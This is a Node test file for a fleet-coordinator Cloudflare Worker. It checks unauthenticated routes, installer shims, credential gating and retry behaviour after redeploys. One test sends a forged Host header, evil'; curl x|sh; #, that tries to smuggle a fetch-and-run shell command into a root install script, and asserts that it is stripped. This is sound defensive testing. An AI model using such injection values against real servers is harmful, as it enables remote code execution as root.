// What the Worker answers WITHOUT a credential.
//
// Everything else in this file's routing is a gate; these four are the holes in
// it, and a hole nobody meant to leave is the failure worth catching. Each one
// is here for a stated reason, and the test is really "the list is still
// exactly this long".
//
// The Durable Object is never reached by any of them, so a stub that throws is
// the right binding: if one of these ever starts fetching the object, this
// fails loudly rather than quietly working.

import test from 'node:test';
import assert from 'node:assert/strict';

import worker from '../worker/src/worker.js';

/** A DO binding that must not be used. */
const noFleet = {
  idFromName() {
    throw new Error('the Durable Object was reached on an unauthenticated route');
  },
  get() {
    throw new Error('the Durable Object was reached on an unauthenticated route');
  },
};

/**
 * Sign-in configured: the one way into a coordinator, and so what gets a
 * request past the 503 every unconfigured one answers.
 */
const SIGNIN = {
  FLEETWRIGHT_AUTH_ISSUERS: 'https://accounts.google.com',
  FLEETWRIGHT_AUTH_AUDIENCES: 'network.thetech.fleetwright',
};

/**
 * Shaped like a device credential, which is all the Worker looks at before
 * handing a request to the object; the stub objects below never check it.
 */
const DEVICE = 'fwk_0123456789abcdef_0123456789abcdef';

/** @param {string} path */
const get = (path, env = {}) =>
  worker.fetch(new Request(`https://fleet.example${path}`), /** @type {any} */ ({ FLEET: noFleet, ...env }));

test('liveness needs nothing, and says nothing', async () => {
  const res = await get('/healthz');
  assert.equal(res.status, 200);
  const body = /** @type {any} */ (await res.json());
  assert.deepEqual(Object.keys(body).sort(), ['ok', 'protocol']);
  // No host names, no counts. A liveness endpoint that leaks the fleet is not
  // a liveness endpoint.
  assert.equal(JSON.stringify(body).includes('host'), false);
});

test('the privacy policy is public, because App Store Connect requires one', async () => {
  const res = await get('/privacy');
  assert.equal(res.status, 200);
  assert.match(String(res.headers.get('content-type')), /text\/html/);
});

test('no page either Worker hands a browser can be framed', async () => {
  // Eighth audit: the frame-ancestors pair the MCP sign-in page carries
  // (#1186) was on no other page, /me among them, where a member pastes a
  // token. The demo Worker's pages too, which have no form yet.
  for (const path of ['/privacy', '/me']) {
    const res = await get(path);
    assert.equal(res.status, 200, path);
    assert.equal(res.headers.get('x-frame-options'), 'DENY', path);
    assert.match(res.headers.get('content-security-policy') || '', /frame-ancestors 'none'/, path);
  }
  const { default: demo } = await import('../worker/src/demo-worker.js');
  for (const path of ['/', '/privacy']) {
    const res = await demo.fetch(new Request(`https://demo.example${path}`), /** @type {any} */ ({}));
    assert.equal(res.headers.get('x-frame-options'), 'DENY', `demo ${path}`);
    assert.match(res.headers.get('content-security-policy') || '', /frame-ancestors 'none'/, `demo ${path}`);
  }
});

test('on the bare tenant domain the demo Worker answers its pages and nothing else, and the demo fleet where it always did', async () => {
  const { default: demo } = await import('../worker/src/demo-worker.js');
  const env = /** @type {any} */ ({ FLEETWRIGHT_PAGES_HOST: 'fltwrt.com' });
  for (const path of ['/', '/docs', '/privacy']) {
    assert.equal((await demo.fetch(new Request(`https://fltwrt.com${path}`), env)).status, 200, path);
  }
  // The demo fleet's API is not answered there, where it would read as a real fleet's.
  for (const path of ['/api/hosts', '/api/me', '/install']) {
    const res = await demo.fetch(new Request(`https://fltwrt.com${path}`), env);
    assert.equal(res.status, 404, path);
    assert.ok(!(await res.text()).includes('demo'), path);
  }
  // At its own address it answers as before.
  assert.equal((await demo.fetch(new Request('https://demo.fltwrt.com/api/hosts'), env)).status, 200);
});

test('the install one-liner carries this fleet\'s address into the installer', async () => {
  // A box being installed has no credential — acquiring one is what the install
  // is for — so this has to sit above the token gate.
  //
  // It used to be a 302. The redirect could not say WHICH FLEET: somebody types
  // `curl -fsSL https://fleet.example/install | sudo sh`, the address is right
  // there in what they typed, and curl follows the redirect and pipes a script
  // that has never heard of it. So the installer asked for a coordinator URL
  // the person had already given.
  const mine = 'https://raw.githubusercontent.com/someone/theirs/main/install/bootstrap.sh';
  for (const path of ['/install', '/install.sh']) {
    const res = await get(path, { FLEETWRIGHT_INSTALL_URL: mine });
    assert.equal(res.status, 200, path);
    const body = await res.text();
    assert.match(body, /FLEETWRIGHT_COORDINATOR_URL='https:\/\/fleet\.example'/, path);
    assert.ok(body.includes(mine), `${path} does not fetch the installer`);
    // Never cached: a stale shim is a box pointed at an address this fleet has
    // moved off.
    assert.equal(String(res.headers.get('cache-control')), 'no-store');
  }
});

test('the shim is six lines and no installer, so the source still lives in the repository', async () => {
  // The redirect's reasoning was "the thing people paste into a root shell
  // should be served by the place that has the source, so it cannot go stale
  // here and cannot be edited here either". That still holds and is the reason
  // this is a bound rather than a preference: everything except the address is
  // fetched, so a coordinator cannot quietly grow an installer.
  const res = await get('/install', { FLEETWRIGHT_INSTALL_URL: 'https://example.invalid/bootstrap.sh' });
  const body = await res.text();
  assert.ok(body.split('\n').filter((l) => l.trim() && !l.trim().startsWith('#')).length <= 6,
    'the /install shim has grown installer logic');
  for (const installerish of ['apt-get', 'systemctl', 'podman', 'npm ', 'useradd']) {
    assert.equal(body.includes(installerish), false, `the shim is doing installer work: ${installerish}`);
  }
});

test('/prereq carries this fleet\'s address into the prerequisite step, which comes from beside the installer', async () => {
  // It was a 302, on the argument that a prerequisite is the same on every
  // box. The Node is; the words are not. prereq.sh tells the person what to
  // type next, and with no address to hand it printed the legacy fleet's: a
  // box handed /prereq by a second fleet was sent to the first one's
  // installer. So it is a shim, as /install is, and exports the address.
  const beside = 'https://raw.githubusercontent.com/someone/theirs/main/install/prereq.sh';
  for (const path of ['/prereq', '/prereq.sh']) {
    const res = await get(path, {
      FLEETWRIGHT_INSTALL_URL: 'https://raw.githubusercontent.com/someone/theirs/main/install/bootstrap.sh',
    });
    assert.equal(res.status, 200, path);
    const body = await res.text();
    assert.match(body, /FLEETWRIGHT_COORDINATOR_URL='https:\/\/fleet\.example'/, path);
    // DERIVED FROM THE INSTALL URL, so both come from one repository at one
    // ref. Running one fork's prerequisites and another's installer is not a
    // state anybody should be able to reach by configuration.
    assert.ok(body.includes(`curl -fsSL '${beside}' | sh`), `${path} does not fetch prereq.sh beside the installer:\n${body}`);
    assert.equal(String(res.headers.get('cache-control')), 'no-store', path);
  }

  const unset = await get('/prereq');
  assert.equal(unset.status, 404);
  assert.match(await unset.text(), /FLEETWRIGHT_INSTALL_URL/);
});

test('the shim carries an address and never a credential', async () => {
  // THE ADDRESS IS NOT A SECRET — it is the URL somebody typed, and it is in
  // their shell history. Joining still costs a six-digit pin, minted by a
  // person in the app, short-lived and single-use.
  //
  // Asserted rather than assumed, because "the installer already knows the
  // coordinator, why not put a token in too" is the obvious next step and it is
  // the one that must never be taken. A static secret served to anybody who
  // curls /install would admit any machine on the internet to the fleet, which
  // is what FLEETWRIGHT_HOST_TOKEN was and why it was removed.
  const res = await get('/install', {
    FLEETWRIGHT_INSTALL_URL: 'https://example.invalid/bootstrap.sh',
    // Every credential this Worker can see, in case one is ever reached for:
    // a retired admin token left in a deployment's secrets included.
    FLEETWRIGHT_API_TOKEN: 'admin-token-value-here',
    FLEETWRIGHT_GITHUB_CLIENT_SECRET: 'github-secret-value',
    FLEETWRIGHT_AUTH_ALLOW: 'somebody@example.com',
  });
  const body = await res.text();

  for (const secret of ['admin-token-value-here', 'github-secret-value', 'somebody@example.com']) {
    assert.equal(body.includes(secret), false, `the installer shim leaked ${secret}`);
  }
  // And nothing shaped like one, so a NEW credential added to the Worker cannot
  // arrive here by being interpolated into a template somebody extends.
  assert.equal(/token|secret|_key|bearer|authorization|pin/i.test(body), false, `the shim mentions a credential: ${body}`);

  // It sets exactly one variable, and it is the address.
  const assignments = [...body.matchAll(/^([A-Z_]+)=/gm)].map((m) => m[1]);
  assert.deepEqual(assignments, ['FLEETWRIGHT_COORDINATOR_URL']);
});

test('a forged Host header cannot reach the root shell', async () => {
  // Without FLEETWRIGHT_PUBLIC_ORIGIN the origin is whatever the client sent,
  // and it is interpolated into a script that runs as root. normaliseOrigin
  // returns scheme://host:port and nothing else; the charset check is the
  // second lock on the same door.
  const res = await worker.fetch(
    new Request('https://fleet.example/install', { headers: { host: "evil'; curl x|sh; #" } }),
    /** @type {any} */ ({ FLEET: noFleet, FLEETWRIGHT_INSTALL_URL: 'https://example.invalid/b.sh' }),
  );
  const body = await res.text();
  assert.equal(/curl x\|sh/.test(body), false, 'a Host header reached the script');

  // And a configured public origin always wins, so a deployment that sets one
  // never depends on the header at all.
  const pinned = await get('/install', {
    FLEETWRIGHT_INSTALL_URL: 'https://example.invalid/b.sh',
    FLEETWRIGHT_PUBLIC_ORIGIN: 'https://fleet.thetech.network',
  });
  assert.match(await pinned.text(), /FLEETWRIGHT_COORDINATOR_URL='https:\/\/fleet\.thetech\.network'/);
});

test('an unconfigured coordinator publishes no installer at all', async () => {
  // THE ONE INHERITED CONSTANT THAT ENDS UP EXECUTING. This route hardcoded
  // upstream's raw URL, and bootstrap.sh installs the code that repository
  // publishes — a verified release on a fresh box, a clone for --from-source —
  // so a fork's own coordinator, on a fork's own domain, handed a root shell a
  // script that installed SOMEBODY ELSE'S CODE. Silently, with nothing for the
  // person pasting it to notice.
  //
  // Refusing is the only safe default. Redirecting to upstream when unset would
  // keep the bug as the behaviour, and a working command that does the wrong
  // thing is worse than an error.
  const res = await get('/install');
  assert.equal(res.status, 404);
  const text = await res.text();
  // NAMES THE VARIABLE and says why it matters, because the person reading this
  // is the one who can set it and "not found" sends them nowhere.
  assert.match(text, /FLEETWRIGHT_INSTALL_URL/);
  assert.match(text, /installs the releases of the repository it is served from/);
});



test('everything else refuses before the object is reached', async () => {
  // Not "we are careful" — the binding above throws, so this asserts that the
  // fleet is unreachable rather than merely unauthorised.
  for (const path of ['/api/hosts', '/api/intent', '/api/clients', '/api/enroll', '/']) {
    const res = await get(path, SIGNIN);
    assert.equal(res.status, 401, path);
  }
});

test('a device credential is passed to the object, and anything else is refused here', async () => {
  // The Durable Object holds the client registry, so it is the only thing that
  // can say whether an fwk_ token is live. The Worker must not guess.
  //
  // And the gate has to LET SOMETHING THROUGH. A comparison was once left
  // reading a deleted variable, so every authenticated request threw
  // ReferenceError — a Worker that refuses everybody looks a lot like a
  // Worker that is working, right up until nothing works.
  let reached = 0;
  const fleet = {
    idFromName: () => 'id',
    get: () => ({ fetch: async () => { reached++; return new Response('{"ok":true}'); } }),
  };
  const env = /** @type {any} */ ({ FLEET: fleet, ...SIGNIN });
  const res = await worker.fetch(new Request('https://fleet.example/api/hosts', { headers: { authorization: 'Bearer fwk_abc_def' } }), env);
  assert.equal(res.status, 200);
  assert.equal(reached, 1);

  const bad = await worker.fetch(new Request('https://fleet.example/api/hosts', { headers: { authorization: 'Bearer nope' } }), env);
  assert.equal(bad.status, 401);
  assert.equal(reached, 1, 'and it never reached the object');
});

test('host routes reach the object without any token at all', async () => {
  // They authenticate by signature, inside the object, which is the only thing
  // holding the enrolled keys.
  let reached = [];
  const fleet = {
    idFromName: () => 'id',
    get: () => ({ fetch: async (/** @type {Request} */ r) => { reached.push(new URL(r.url).pathname); return new Response('{}'); } }),
  };
  const env = /** @type {any} */ ({ FLEET: fleet, ...SIGNIN });
  for (const path of ['/host/connect', '/api/host/challenge', '/api/host/verify', '/api/enroll/host']) {
    await worker.fetch(new Request(`https://fleet.example${path}`), env);
  }
  assert.deepEqual(reached, ['/host/connect', '/api/host/challenge', '/api/host/verify', '/api/enroll/host']);
});

// --- the credential is read once ---------------------------------------------

import { Fleet } from '../worker/src/fleet-do.js';

/** The Worker with a REAL Durable Object behind it, not a stub. */
function wired() {
  const storage = new Map();
  const state = {
    storage: {
      get: async (/** @type {string} */ k) => storage.get(k),
      put: async (/** @type {string} */ k, /** @type {any} */ v) => storage.set(k, JSON.parse(JSON.stringify(v))),
    },
    blockConcurrencyWhile: (/** @type {() => any} */ fn) => fn(),
    getWebSockets: () => [],
    setAlarm: () => {},
  };
  const fleet = new Fleet(/** @type {any} */ (state), {});
  return {
    fleet,
    env: /** @type {any} */ ({
      FLEET: { idFromName: () => 'id', get: () => fleet },
      ...SIGNIN,
    }),
  };
}

test('the four characters fwk_ in a query parameter are not a credential', async () => {
  // They were. worker.js accepted `?token=` as well as the header; the Durable
  // Object read the header and only the header. So `?token=fwk_` passed the
  // Worker's "this looks like a device credential, let the object judge it"
  // check and reached an object that saw no credential, judged nothing and
  // answered — list hosts, send intents, mint pins, revoke machines.
  //
  // Wired to a REAL Fleet object rather than a stub, because a stub would have
  // answered 200 to all of this and proved nothing.
  const { env } = wired();
  for (const token of ['fwk_', 'fwk_x', 'fwk_anything_at_all', 'fwk_0000000000_0000000000']) {
    const res = await worker.fetch(new Request(`https://fleet.example/api/hosts?token=${token}`), env);
    assert.equal(res.status, 401, token);
  }
});

test('a real device credential still works both ways round', async () => {
  // The query form is not a mistake to be removed — §7 wants a Shortcut to be
  // able to call this through "Get Contents of URL", which cannot set headers.
  const { fleet, env } = wired();
  const { token } = await fleet.core.clients.issue('a phone (someone@example.com)');

  const query = await worker.fetch(new Request(`https://fleet.example/api/hosts?token=${token}`), env);
  assert.equal(query.status, 200);

  const header = await worker.fetch(
    new Request('https://fleet.example/api/hosts', { headers: { authorization: `Bearer ${token}` } }),
    env,
  );
  assert.equal(header.status, 200);
});

test('a revoked credential is refused in the query form too', async () => {
  const { fleet, env } = wired();
  const { token, client } = await fleet.core.clients.issue('a lost phone (someone@example.com)');
  fleet.core.clients.revoke(client.id);

  const res = await worker.fetch(new Request(`https://fleet.example/api/hosts?token=${token}`), env);
  assert.equal(res.status, 401);
});

test('the privacy policy describes the app that exists', async () => {
  // It is the URL App Store Connect points at, and it predated sign-in: it said
  // Fleetwright collects nothing, that there is no account, and that you type an
  // API token into Settings. All three became false, and it contradicted the
  // Data Safety declaration in apps/store-listing.md.
  const res = await get('/privacy');
  const html = await res.text();

  for (const required of ['email', 'Keychain', 'Share My Email', 'sign in']) {
    assert.ok(html.toLowerCase().includes(required.toLowerCase()), `does not mention ${required}`);
  }
  assert.equal(html.includes('collects nothing'), false, 'it collects an email address now');
  assert.equal(/API token you enter/.test(html), false, 'nobody types a token any more');
});

// --- a deploy landing mid-request -------------------------------------------

test('a Durable Object reset replays a safe request instead of failing it', async () => {
  // EVERY WORKER DEPLOY EVICTS LIVE DURABLE OBJECTS. Cloudflare throws
  // "Durable Object reset because its code was updated." into whatever was in
  // flight; there is nothing wrong with the object. It arrived as this fleet's
  // first production error report, on /api/host/challenge, from a host that
  // reconnected seconds later on its own.
  //
  // The bug was the ANSWER, not the event: an unhandled throw became a 500.
  let attempts = 0;
  const fleet = {
    idFromName: () => 'id',
    get: () => ({
      fetch: async () => {
        attempts++;
        if (attempts === 1) throw new Error('Durable Object reset because its code was updated.');
        return new Response('{"ok":true,"nonce":"abc"}', { status: 200 });
      },
    }),
  };
  const res = await worker.fetch(
    new Request('https://fleet.example/api/host/challenge', { method: 'POST', body: '{"hostId":"deb132"}' }),
    /** @type {any} */ ({ FLEET: fleet, ...SIGNIN }),
  );
  assert.equal(res.status, 200);
  assert.equal(attempts, 2, 'the request should have been replayed once');
  assert.match(await res.text(), /nonce/);
});

test('a request that cannot be safely replayed gets 503 and a Retry-After', async () => {
  // WHY NOT RETRY EVERYTHING. The reset arrives with no way to know whether the
  // object had already acted. Replaying /api/enroll spends a single-use pin
  // twice; replaying a `start` intent from a caller with no idempotency id runs
  // two sessions. "It may or may not have happened, come back" is the honest
  // answer, and a caller that knows to come back is better served than one
  // handed a 500 and a guess.
  const fleet = {
    idFromName: () => 'id',
    get: () => ({
      fetch: async () => {
        throw new Error('Durable Object reset because its code was updated.');
      },
    }),
  };
  const res = await worker.fetch(
    new Request('https://fleet.example/api/intent', {
      method: 'POST',
      body: '{"verb":"start"}',
      headers: { authorization: `Bearer ${DEVICE}` },
    }),
    /** @type {any} */ ({ FLEET: fleet, ...SIGNIN }),
  );
  assert.equal(res.status, 503);
  assert.equal(res.headers.get('retry-after'), '2');
  const body = /** @type {any} */ (await res.json());
  assert.equal(body.error.code, 'restarting');
  assert.match(body.text, /Nothing was lost/);
});

test('a GET that acts is not replayed, and a GET that reads still is', async () => {
  // "GET changes nothing" was the rule, and the shorthand broke it: fleet-do.js
  // runs `start`, `stop` and `resume` on `GET /api/<verb>/<name>` for callers
  // that can only send a GET, with no idempotency id. Replayed after a reset
  // that may have landed after the object acted, `start` is two sessions — the
  // case the POST path already refuses, arriving by the other door.
  const reset = () => {
    let attempts = 0;
    const fleet = {
      idFromName: () => 'id',
      get: () => ({
        fetch: async () => {
          attempts++;
          if (attempts === 1) throw new Error('Durable Object reset because its code was updated.');
          return new Response('{"ok":true}', { status: 200 });
        },
      }),
    };
    return { fleet, attempts: () => attempts };
  };
  /** @param {string} path @param {any} fleet */
  const call = (path, fleet) =>
    worker.fetch(
      new Request(`https://fleet.example${path}`, { headers: { authorization: `Bearer ${DEVICE}` } }),
      /** @type {any} */ ({ FLEET: fleet, ...SIGNIN }),
    );

  for (const path of ['/api/start/deb132', '/api/stop/fix-ci', '/api/resume/fix-ci?choice=1', '/api/start']) {
    const { fleet, attempts } = reset();
    const res = await call(path, fleet);
    assert.equal(attempts(), 1, `${path} was replayed after a reset`);
    assert.equal(res.status, 503, path);
    assert.equal(/** @type {any} */ ((await res.json()).error).code, 'restarting', path);
  }

  // The negative control: a read through the same shorthand keeps its replay,
  // so the refusal above is the verb and not every GET under /api.
  for (const path of ['/api/status/fix-ci', '/api/hosts']) {
    const { fleet, attempts } = reset();
    const res = await call(path, fleet);
    assert.equal(attempts(), 2, `${path} should still be replayed once`);
    assert.equal(res.status, 200, path);
  }
});

test('a replay that is reset again answers, rather than becoming a 500', async () => {
  // THE SECOND REPORT ON THIS ROUTE, and it named callFleet: the replay above
  // was awaited OUTSIDE the try that caught the first reset, so a request
  // retried into the middle of a still-rolling deploy threw straight past the
  // handler. /api/host/challenge is the one route safe to retry, and it was
  // the one route where retrying could still produce the 500 the whole
  // function exists to avoid.
  let attempts = 0;
  const fleet = {
    idFromName: () => 'id',
    get: () => ({
      fetch: async () => {
        attempts++;
        throw new Error('Durable Object reset because its code was updated.');
      },
    }),
  };
  const res = await worker.fetch(
    new Request('https://fleet.example/api/host/challenge', { method: 'POST', body: '{"hostId":"deb132"}' }),
    /** @type {any} */ ({ FLEET: fleet, ...SIGNIN }),
  );
  assert.equal(attempts, 2, 'one replay, and not a loop against a deploy in progress');
  assert.equal(res.status, 503);
  assert.equal(res.headers.get('retry-after'), '2');
  assert.equal(/** @type {any} */ ((await res.json()).error).code, 'restarting');
});

test('a real failure during the replay is still raised, not swallowed', async () => {
  // The narrowness of isObjectReset has to hold on the second attempt too.
  // Catching everything there would turn a genuine fault into "come back in two
  // seconds" — advice that cannot work, given to a caller who will follow it.
  let attempts = 0;
  const fleet = {
    idFromName: () => 'id',
    get: () => ({
      fetch: async () => {
        attempts++;
        throw new Error(
          attempts === 1 ? 'Durable Object reset because its code was updated.' : 'storage quota exceeded',
        );
      },
    }),
  };
  const res = await worker.fetch(
    new Request('https://fleet.example/api/host/challenge', { method: 'POST', body: '{}' }),
    /** @type {any} */ ({ FLEET: fleet, ...SIGNIN }),
  );
  assert.equal(attempts, 2);
  // It leaves callFleet as a throw, which the handler below turns into the 500
  // that also reaches the reporter — the opposite of being told to come back.
  assert.equal(res.status, 500);
  assert.equal(/** @type {any} */ ((await res.json()).error).code, 'internal');
});

test('a real failure is still a real failure', async () => {
  // Matching on the message is how these are recognised, so the match has to be
  // narrow. Anything broader would swallow a genuine fault and retry it, which
  // is how a bug becomes a bug that happens twice.
  const fleet = {
    idFromName: () => 'id',
    get: () => ({
      fetch: async () => {
        throw new TypeError('undefined is not a function');
      },
    }),
  };
  // It used to assert the throw PROPAGATED, which was the right test until the
  // top-level guard started answering JSON — a Worker that throws hands the
  // caller a Cloudflare error page, and no client can read one.
  //
  // The property that matters is unchanged and is what this asserts now: a real
  // fault is NOT mistaken for a Durable Object reset and quietly retried. It
  // comes back as an internal error, once.
  const res = await worker.fetch(
    new Request('https://fleet.example/api/host/challenge', { method: 'POST', body: '{}' }),
    /** @type {any} */ ({ FLEET: fleet, ...SIGNIN }),
  );
  assert.equal(res.status, 500);
  const body = /** @type {any} */ (await res.json());
  assert.equal(body.error.code, 'internal');
  assert.equal(body.error.code === 'restarting', false, 'a genuine fault was treated as a redeploy');
});

// --- a throw is never an HTML error page ------------------------------------

test('an unhandled throw answers JSON, not a Cloudflare error page', async () => {
  // A beta tester got `Unexpected token 'e', "error code: 1101" is not valid
  // JSON` from an MCP call. 1101 is Cloudflare's "the Worker threw", and what
  // reaches the caller is Cloudflare's error PAGE — so every JSON client gets a
  // parse error naming a token and has to work backwards from a five-character
  // code to "something crashed upstream".
  //
  // This does not fix the throw (#313 is still unexplained and unreproduced).
  // It fixes the shape: a caller gets a reason, and the exception still reaches
  // the reporter.
  const fleet = {
    idFromName: () => 'id',
    get: () => ({
      fetch: async () => {
        throw new TypeError('something upstream exploded');
      },
    }),
  };
  const res = await worker.fetch(
    new Request('https://fleet.example/api/hosts', { headers: { authorization: `Bearer ${DEVICE}` } }),
    /** @type {any} */ ({ FLEET: fleet, ...SIGNIN }),
  );
  assert.equal(res.status, 500);
  const body = /** @type {any} */ (await res.json());
  assert.equal(body.error.code, 'internal');
  // Says whose fault it is, and that retrying will not help — the two facts the
  // parse error withheld.
  assert.match(body.text, /fault here/);
  assert.match(body.text, /do it again/);
});
